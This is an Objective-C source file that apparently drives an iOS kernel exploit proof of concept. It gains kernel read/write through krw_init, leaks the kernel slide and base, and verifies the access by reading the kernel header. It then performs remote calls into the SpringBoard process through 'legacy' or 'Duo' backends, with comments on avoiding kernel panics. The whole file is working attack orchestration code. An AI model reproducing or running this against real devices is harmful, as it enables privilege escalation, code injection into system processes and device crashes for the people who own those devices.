#import "bridging_header.h"
#import "bulk_session_lease.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "rc_compat.h"
#import "remotecall.h"
#import "remotecall/duo_milestone.h"
#import "remotecall/duo_worker_io.h"

#import <mach-o/loader.h>

static void DemoLog(NSString *line)
{
    NSLog(@"[Demo] %@", line);
}

static BOOL RunDuo(void)
{
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });

    RCDuoWorkerIO io = {.fd = -1};
    NSError *error = nil;
    BOOL attached = RCDuoWorkerIOConnect(&io, NULL, &error) &&
                    krw_duo_attach_worker_io(&io, &error);
    BOOL passed = attached && krw_duo_remote_call(nil, ^(NSString *line) {
        DemoLog(line);
    }, &error);

    if (attached) krw_duo_detach_worker_io();
    if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
        RCDuoWorkerIOQuiesce(&io, NULL);
        RCDuoWorkerIOClose(&io);
    }
    if (!passed) {
        DemoLog([NSString stringWithFormat:@"Duo RemoteCall failed: %@",
            error.localizedDescription ?: @"unknown error"]);
    }
    return passed;
}

static BOOL RunLegacy(void)
{
    if (!rc_compat_init()) {
        DemoLog(@"legacy compatibility layout is unavailable");
        return NO;
    }

    NSString *error = nil;
    if (!RCBulkSessionBegin(&error)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session begin failed; reboot before retrying: %@", error]);
        return NO;
    }

    int status = rc_run(nil);
    NSString *endError = nil;
    if (!RCBulkSessionEnd(&endError)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session end failed; reboot before retrying: %@", endError]);
        return NO;
    }
    if (status != 0) {
        DemoLog([NSString stringWithFormat:@"RemoteCall failed: %d", status]);
        return NO;
    }
    return YES;
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL))
{
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        /* The app supplies only the run request. krw_init derives live kernel
         * addresses, then RCDemoResolveTarget proves the current object layout.
         * A 39-bit target uses the legacy backend and a 42-bit target uses Duo.
         * Each backend must restore its temporary state before krw_deinit
         * restores the socket carrier. Closing an unsafe carrier can panic the
         * device, so an unsafe backend retains the session and requires reboot. */
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
        });
        if (status != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:@"krw_init failed: %@",
                krw_last_error()]);
            krw_deinit();
            finish(NO);
            return;
        }

        KRWInfo info = krw_info();
        DemoLog([NSString stringWithFormat:
            @"krw ready slide=%#llx base=%#llx",
            info.kernelSlide, info.kernelBase]);

        if (!remoteCall) {
            uint32_t magic = 0;
            BOOL passed = krw_kreadbuf(info.kernelBase, &magic,
                                       sizeof(magic)) == KRWStatusOK &&
                          magic == MH_MAGIC_64;
            DemoLog(passed ? @"KRW POC PASS" :
                [NSString stringWithFormat:
                    @"KRW POC read failed: magic=%#x error=%@",
                    magic, krw_last_error()]);
            if (krw_deinit() != KRWStatusOK) passed = NO;
            finish(passed);
            return;
        }

        NSString *error = nil;
        if (!RCDemoResolveTarget(&error)) {
            DemoLog([NSString stringWithFormat:
                @"RemoteCall layout resolution failed: %@",
                error ?: @"unknown error"]);
            krw_deinit();
            finish(NO);
            return;
        }

        RCDemoTarget target = RCDemoCurrentTarget();
        if (target == RCDemoTargetUnsupported) {
            DemoLog(@"RemoteCall target is unsupported");
            krw_deinit();
            finish(NO);
            return;
        }

        pid_t springBoardPID = RCDemoPIDForName("SpringBoard");
        if (springBoardPID <= 1) {
            DemoLog(@"SpringBoard process lookup failed");
            krw_deinit();
            finish(NO);
            return;
        }
        DemoLog([NSString stringWithFormat:@"SpringBoard pid=%d",
            springBoardPID]);

        BOOL duo = target == RCDemoTargetDuo;
        if (!duo && !RCBulkSessionAdmit(&error)) {
            DemoLog(error ?: @"bulk session admission failed");
            krw_deinit();
            finish(NO);
            return;
        }

        BOOL passed = duo ? RunDuo() : RunLegacy();
        if ((duo && krw_duo_worker_io_quarantined()) ||
            (!duo && rc_session_unsafe())) {
            DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
            passed = NO;
        } else if (krw_deinit() != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@",
                krw_last_error()]);
            passed = NO;
        }
        finish(passed);
    });
}
